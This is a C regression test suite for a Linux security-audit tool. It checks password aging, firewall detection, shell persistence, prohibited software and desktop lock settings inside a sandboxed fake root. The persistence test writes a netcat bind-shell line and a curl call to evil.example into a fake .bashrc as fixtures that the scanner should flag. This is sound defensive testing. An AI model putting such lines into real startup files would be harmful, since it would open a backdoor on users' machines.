/* selftest_fix20261211l_shardd.c — deep9 修复轮分片 D 回归组。
 * 覆盖 P1-9/10/12/13/14、P2-13/14/15/17/18/23/24/25/26、疑似 6/7、U4。
 * 沙箱假根（CCS_AUDIT_ROOT）+ 自有计数器，Linux-only。 */
#include <stdio.h>
#include "selftest.h"
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <unistd.h>
#include <limits.h>
#include <time.h>

#include "../src/util.h"
#include "../src/config.h"
#include "../src/engine/engine.h"
#include "../src/core/registry.h"
#include "../src/core/txn.h"
#include "../src/core/forensics.h"
#include "../src/vendor/linux/checks.h"

static int g_pass = 0, g_fail = 0, g_skip = 0;
static char g_sandbox[PATH_MAX];
static char g_vroot[PATH_MAX];
static int g_cfgseq = 0, g_bkseq = 0;

#define CHECK(cond) do { \
    if (cond) { g_pass++; printf("PASS %s:%d\n", __func__, __LINE__); } \
    else { g_fail++; printf("FAIL %s:%d  (%s)\n", __func__, __LINE__, #cond); } \
} while (0)

static char *spath(const char *rel) { char *p = str_fmt("%s/%s", g_sandbox, rel); spath_register(p); return p; }
static char *vpath(const char *abs) { return str_fmt("%s%s", g_vroot, abs); }

static void wfile(const char *path, const char *content)
{
    char *dir = xstrdup(path);
    char *slash = strrchr(dir, '/');
    if (slash) { *slash = '\0'; mkdir_p(dir, 0755); }
    free(dir);
    FILE *f = fopen(path, "wb");
    if (!f) { fprintf(stderr, "shardd: cannot write %s\n", path); exit(1); }
    fputs(content, f);
    fclose(f);
    chmod(path, 0644); /* deep17 umask 无关 */
}
static void vwfile(const char *abs, const char *content)
{
    char *p = vpath(abs); wfile(p, content); free(p);
}
static void vmkdir(const char *abs, unsigned mode)
{
    char *p = vpath(abs); mkdir_p(p, (mode_t)mode); chmod(p, (mode_t)mode); free(p);
}
static void vchmod(const char *abs, unsigned mode)
{
    char *p = vpath(abs); chmod(p, (mode_t)mode); free(p);
}
static void vrm(const char *abs)
{
    char *p = vpath(abs); rm_rf(p); free(p);
}
static void set_cfg(const char *text)
{
    char name[32];
    snprintf(name, sizeof(name), "cfg%d.conf", g_cfgseq++);
    char *p = spath(name);
    wfile(p, text);
    if (cfg_load(p) != 0) { fprintf(stderr, "shardd: cfg_load failed\n"); exit(1); }
    spath_release(p);
}
static const struct check_item *find_item(const char *id)
{
    int n = 0;
    const struct check_item *all = registry_platform_all("linux", &n);
    for (int i = 0; i < n; i++)
        if (strcmp(all[i].id, id) == 0) return &all[i];
    return NULL;
}
static int scan_has_status(const struct check_item *it, int status, const char *needle)
{
    struct findings f = {0};
    it->scan(&f);
    int found = 0;
    for (int i = 0; i < f.n; i++)
        if (f.v[i].status == status && strstr(f.v[i].detail, needle)) found = 1;
    findings_free(&f);
    return found;
}
static int scan_has(const struct check_item *it, const char *needle)
{
    struct findings f = {0};
    it->scan(&f);
    int found = 0;
    for (int i = 0; i < f.n; i++)
        if (strstr(f.v[i].detail, needle)) found = 1;
    findings_free(&f);
    return found;
}
static int scan_has_fail(const struct check_item *it)
{
    struct findings f = {0};
    it->scan(&f);
    int found = 0;
    for (int i = 0; i < f.n; i++)
        if (f.v[i].status == F_FAIL) found = 1;
    findings_free(&f);
    return found;
}

static void write_accounts(long lastchg, long maxv)
{
    vwfile("/etc/passwd",
           "root:x:0:0:root:/root:/bin/bash\n"
           "alice:x:1000:1000:Alice:/home/alice:/bin/bash\n"
           "nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin\n");
    char *sh = str_fmt("root:$6$abc:%ld:0:90:7:::\n"
                       "alice:$6$abc:%ld:0:%ld:7:::\n",
                       lastchg, lastchg, maxv);
    vwfile("/etc/shadow", sh);
    free(sh);
    vmkdir("/home/alice", 0750);
    vmkdir("/root", 0700);
}

static void test_decode(void)
{
    char *plain = NULL, *chain = NULL;
    double conf = 0;
    CHECK(forensics_decode_best("Qenpnelf ng qnja", &plain, &chain, &conf) == 1);
    CHECK(plain && strcmp(plain, "Dracarys at dawn") == 0);
    CHECK(chain && strcmp(chain, "rot13") == 0);
    free(plain); free(chain); plain = chain = NULL;
    CHECK(forensics_decode_best("Lnj ehbl ab ren hbL", &plain, &chain, &conf) == 1);
    CHECK(plain && strstr(plain, "You are on your wa") != NULL);
    CHECK(chain && strstr(chain, "reverse") != NULL);
    free(plain); free(chain); plain = chain = NULL;
    /* 纯乱码不得成候选 */
    CHECK(forensics_decode_best("xqzjkvbnmqwzx", &plain, &chain, &conf) == 0);
    free(plain); free(chain);
}

static void test_mask_and_config(void)
{
    char *m = mask_secrets("APT::Periodic::Update-Package-Lists \"1\";");
    CHECK(m && strstr(m, "APT::Periodic::Update-Package-Lists") != NULL);
    free(m);
    m = mask_secrets("alice:Secret123");
    CHECK(m && strcmp(m, "alice:***") == 0);
    free(m);
    /* P2-24：解析失败回滚 */
    cfg_reset();
    set_cfg("[core]\ndestructive = true\n[linux.files]\nmedia_action = quarantine\n");
    char *bad = spath("bad.conf");
    wfile(bad, "[core]\ndestructive = false\nthis is not ini\n");
    CHECK(cfg_load(bad) != 0);
    spath_release(bad);
    CHECK(cfg_get_bool("core", "destructive", 0) == 1); /* 未被截断配置覆盖 */
    const char *ma = cfg_get("linux.files", "media_action");
    CHECK(ma && strcmp(ma, "quarantine") == 0);
    /* P2-25：大小写不敏感 + 无法识别回落默认（告警走 stderr） */
    set_cfg("[core]\ndestructive = True\nquarantine_enabled = maybe\n");
    CHECK(cfg_get_bool("core", "destructive", 0) == 1);
    CHECK(cfg_get_bool("core", "quarantine_enabled", 1) == 1);
    CHECK(cfg_get_bool("core", "quarantine_enabled", 0) == 0);
    set_cfg("[core]\ndestructive = false\nquarantine_enabled = true\n");
}

static void test_eng_types_and_required(void)
{
    vmkdir("/usr/bin/chromium", 0755);
    char *p = vpath("/usr/bin/chromium");
    CHECK(eng_exists(p) == 1);
    CHECK(eng_is_regular_file(p) == 0);
    CHECK(eng_is_executable_file(p) == 0);
    CHECK(eng_is_directory(p) == 1);
    free(p);
    set_cfg("[scenario]\nrequired_software = chromium\n");
    const struct check_item *it = find_item("required_software");
    CHECK(it != NULL);
    /* U4：同名目录不算已安装 */
    CHECK(scan_has_status(it, F_FAIL, "chromium 未安装"));
    CHECK(!scan_has(it, "已安装"));
    /* 非可执行普通文件也不算 */
    vrm("/usr/bin/chromium");
    vwfile("/usr/bin/chromium", "x");
    vchmod("/usr/bin/chromium", 0644);
    CHECK(scan_has_status(it, F_FAIL, "chromium 未安装"));
    /* 可执行体存在但 dpkg 未登记 → WARN 区分证据，不报包已安装 */
    vchmod("/usr/bin/chromium", 0755);
    CHECK(scan_has_status(it, F_WARN, "同名可执行体存在"));
    CHECK(!scan_has_status(it, F_PASS, "包已安装"));
    vrm("/usr/bin/chromium");
    set_cfg("[scenario]\nrequired_software =\n");
}

static void test_password_age(void)
{
    const struct check_item *it = find_item("user_password_age");
    CHECK(it != NULL);
    long td = (long)(time(NULL) / 86400);
    set_cfg("[linux.password_age]\nmax_days = 90\n");
    write_accounts(td - 200, 90);
    CHECK(!scan_has_fail(it));
    CHECK(scan_has_status(it, F_WARN, "alice 密码已 200 天未改"));
    write_accounts(td - 200, 99999);
    CHECK(scan_has_status(it, F_FAIL, "alice 密码永不过期"));
    write_accounts(td - 10, 180);
    CHECK(scan_has_status(it, F_FAIL, "shadow max=180"));
    write_accounts(td - 10, 90);
    CHECK(scan_has_status(it, F_PASS, "shadow max 均"));
}

static void test_persistence_kernel_home_hygiene(void)
{
    write_accounts((long)(time(NULL) / 86400) - 10, 90);
    const struct check_item *it = find_item("persistence_shell");
    CHECK(it != NULL);
    vwfile("/etc/bash.bashrc",
           "function command_not_found_handle {\n"
           "    echo \"$PROMPT_COMMAND\"\n"
           "}\n");
    vwfile("/home/alice/.bashrc", "# ok\n");
    CHECK(!scan_has_fail(it));
    vwfile("/home/alice/.bashrc", "nc -l -p 4444 -e /bin/sh\n");
    CHECK(scan_has_status(it, F_FAIL, "shell 启动文件含可疑命令"));
    vwfile("/home/alice/.bashrc", "PROMPT_COMMAND='curl http://evil.example/x'\n");
    CHECK(scan_has_status(it, F_FAIL, "shell 启动文件含可疑命令"));
    vwfile("/home/alice/.bashrc", "# ok\n");
    vrm("/etc/bash.bashrc");

    it = find_item("kernel_modules");
    vrm("/etc/modprobe.d");
    vwfile("/etc/modules", "lp\n");
    CHECK(scan_has_status(it, F_WARN, "未加入 modprobe 黑名单"));
    CHECK(!scan_has(it, "均已黑名单且未加载"));

    it = find_item("home_directory_perms");
    vrm("/home/alice");
    CHECK(scan_has_status(it, F_FAIL, "alice 家目录不存在"));
    CHECK(!scan_has(it, "nobody"));
    CHECK(!scan_has(it, "/nonexistent"));
    /* fix dry-run：排队 mkdir alice + chown，不排 /nonexistent */
    {
        char bk[64];
        snprintf(bk, sizeof(bk), "bk%d", g_bkseq++);
        char *bd = spath(bk);
        FILE *logf = tmpfile();
        struct txn_round *rd = txn_round_begin(bd, logf);
        spath_release(bd);
        struct txn *t = txn_new(rd, it->id, 1);
        CHECK(t != NULL);
        if (t) {
            CHECK(it->fix(t) == 0);
            CHECK(txn_commit(t) == 0);
            txn_free(t);
        }
        txn_round_end(rd);
        fflush(logf);
        rewind(logf);
        char buf[8192];
        size_t n = fread(buf, 1, sizeof(buf) - 1, logf);
        buf[n] = '\0';
        fclose(logf);
        CHECK(strstr(buf, "mkdir") != NULL && strstr(buf, "home/alice") != NULL);
        CHECK(strstr(buf, "chown") != NULL);
        CHECK(strstr(buf, "nonexistent") == NULL);
    }
    vmkdir("/home/alice", 0750);
    CHECK(!scan_has_fail(it));

    it = find_item("accounts_hygiene");
    vwfile("/etc/group", "root:x:0:\nshadow:x:42:\n");
    vchmod("/etc/shadow", 0640);
    CHECK(!scan_has(it, "/etc/shadow 权限"));
    vchmod("/etc/shadow", 0644);
    CHECK(scan_has_status(it, F_WARN, "/etc/shadow 权限 0644"));
    vchmod("/etc/shadow", 0640);
}

static void test_unattended_and_prohib(void)
{
    const struct check_item *it = find_item("unattended_upgrades");
    CHECK(it != NULL);
    set_cfg("[profile.effective]\n"
            "checks.unattended_upgrades.expected_values.Update-Package-Lists =\n"
            "checks.unattended_upgrades.expected_values.Unattended-Upgrade =\n");
    vwfile("/etc/apt/apt.conf.d/20auto-upgrades",
           "APT::Periodic::Update-Package-Lists \"1\";\n");
    CHECK(scan_has_status(it, F_PASS, "Update-Package-Lists=\"1\" 符合目标"));
    CHECK(scan_has_status(it, F_WARN, "Unattended-Upgrade 未设置"));
    CHECK(!scan_has_status(it, F_FAIL, "Unattended-Upgrade"));

    /* P1-10：pyrdp 归档与 doona 散落文件 */
    set_cfg("[core]\ndestructive = false\n[linux.files]\nsuspicious_scan_dirs = /usr/games\n");
    vwfile("/usr/games/pyrdp-master.zip", "zip");
    it = find_item("suspicious_files");
    CHECK(scan_has_status(it, F_FAIL, "pyrdp-master.zip"));
    it = find_item("prohibited_software");
    CHECK(scan_has_status(it, F_FAIL, "pyrdp-master.zip"));
    vrm("/usr/games/pyrdp-master.zip");
    set_cfg("[linux.files]\nsuspicious_scan_dirs = /tmp /home\n");
}

static void test_firewall(void)
{
    const struct check_item *it = find_item("firewall");
    CHECK(it != NULL);
    char *stub = spath("fwstub");
    mkdir_p(stub, 0755);
    char *nft = str_fmt("%s/nft", stub);
    wfile(nft, "#!/bin/sh\necho 'chain input { type filter hook input priority 0; }'\n");
    chmod(nft, 0755);
    free(nft);
    const char *oldpath = getenv("PATH");
    char *saved = oldpath ? xstrdup(oldpath) : NULL;
    setenv("PATH", stub, 1);
    set_cfg("[linux.firewall]\nbackend = auto\nrequire_ufw = true\n");
    CHECK(scan_has_status(it, F_FAIL, "UFW 未启用"));
    CHECK(scan_has_status(it, F_WARN, "nftables 规则集活跃"));
    CHECK(!scan_has_status(it, F_PASS, "nftables 已加载"));
    set_cfg("[linux.firewall]\nbackend = auto\nrequire_ufw = false\n");
    CHECK(scan_has_status(it, F_PASS, "nftables 已加载"));
    if (saved) setenv("PATH", saved, 1);
    else unsetenv("PATH");
    free(saved);
    spath_release(stub);
}

static void test_media_and_skip_reason(void)
{
    const struct check_item *it = find_item("media_files");
    CHECK(it != NULL);
    set_cfg("[linux.files]\nmedia_scan_dirs = /home\n[core]\ndestructive = false\nquarantine_enabled = true\n");
    for (int i = 0; i < 305; i++) {
        char rel[64];
        snprintf(rel, sizeof(rel), "/home/alice/m%03d.mp3", i);
        vwfile(rel, "x");
    }
    CHECK(scan_has_status(it, F_FAIL, "至少 300 个媒体文件"));
    CHECK(scan_has(it, "已截断"));
    /* P2-17：destructive 未开启时 fix 跳过并给出原因 */
    char bk[64];
    snprintf(bk, sizeof(bk), "bk%d", g_bkseq++);
    char *bd = spath(bk);
    FILE *logf = tmpfile();
    struct txn_round *rd = txn_round_begin(bd, logf);
    spath_release(bd);
    struct txn *t = txn_new(rd, it->id, 1);
    CHECK(t != NULL);
    if (t) {
        ccs_fix_skip_reason_clear();
        CHECK(it->fix(t) == 2);
        const char *reason = ccs_fix_skip_reason();
        CHECK(reason && strstr(reason, "destructive 未开启") != NULL);
        txn_free(t);
    }
    txn_round_end(rd);
    fclose(logf);
    for (int i = 0; i < 305; i++) {
        char rel[64];
        snprintf(rel, sizeof(rel), "/home/alice/m%03d.mp3", i);
        vrm(rel);
    }
    set_cfg("[linux.files]\nmedia_scan_dirs = /home /tmp /opt\n");
}

static void test_cinnamon(void)
{
    const struct check_item *it = find_item("cinnamon_security");
    CHECK(it != NULL);
    vwfile("/etc/linuxmint/info", "RELEASE=21.2\nCODENAME=victoria\nEDITION=Cinnamon\n");
    vwfile("/etc/os-release", "ID=linuxmint\nVERSION_ID=\"21.2\"\nVERSION_CODENAME=victoria\nUBUNTU_CODENAME=jammy\n");
    vwfile("/usr/bin/cinnamon-session", "x");
    vchmod("/usr/bin/cinnamon-session", 0755);
    vwfile("/etc/dconf/db/local.d/00-defaults",
           "[org/cinnamon/desktop/screensaver]\nlock-enabled=true\n");
    write_accounts((long)(time(NULL) / 86400) - 10, 90);
    vwfile("/home/alice/.config/dconf/user", "GVDB....lock-enabled....");
    CHECK(scan_has_status(it, F_WARN, "用户级 dconf 覆盖"));
    CHECK(scan_has(it, "alice:lock-enabled"));
    /* 系统 locks 锁定后覆盖不生效 → 不再 WARN */
    vwfile("/etc/dconf/db/local.d/locks/00-locks",
           "/org/cinnamon/desktop/screensaver/lock-enabled\n");
    CHECK(!scan_has(it, "用户级 dconf 覆盖"));
    vrm("/etc/dconf");
    vrm("/home/alice/.config/dconf/user");
    vrm("/etc/linuxmint");
    vrm("/usr/bin/cinnamon-session");
}

void run_fix20261211l_shardd_selftests(void)
{
    g_pass = g_fail = g_skip = 0;
#if !defined(__linux__) && !defined(__COSMOPOLITAN__)
    /* APE 在 Linux 宿主上同样跑本组（fake-root 夹具，与 shardc 同口径）；
     * cosmocc 不定义 __linux__，旧守卫使整组在 artifact 内 SKIP 且
     * 9 个 test 函数报 unused 警告（集成 cp-artifact 实证）。 */
    g_skip++;
    printf("SKIP fix20261211l_shardd (Linux-only)\n");
    return;
#else
    char tmpl[] = "/tmp/ccs-shardd-XXXXXX";
    if (!mkdtemp(tmpl)) { g_fail++; printf("FAIL shardd mkdtemp\n"); return; }
    snprintf(g_sandbox, sizeof(g_sandbox), "%s", tmpl);
    char *vr = spath("vroot");
    snprintf(g_vroot, sizeof(g_vroot), "%s", vr);
    spath_release(vr);
    mkdir_p(g_vroot, 0755);
    setenv("CCS_AUDIT_ROOT", g_vroot, 1);
    cfg_reset();
    set_cfg("[core]\ndestructive = false\nquarantine_enabled = true\n");
    test_decode();
    test_mask_and_config();
    test_eng_types_and_required();
    test_password_age();
    test_persistence_kernel_home_hygiene();
    test_unattended_and_prohib();
    test_firewall();
    test_media_and_skip_reason();
    test_cinnamon();
    unsetenv("CCS_AUDIT_ROOT");
    cfg_reset();
#endif
}
int fix20261211l_shardd_selftest_failures(void) { return g_fail; }
int fix20261211l_shardd_selftest_skips(void) { return g_skip; }
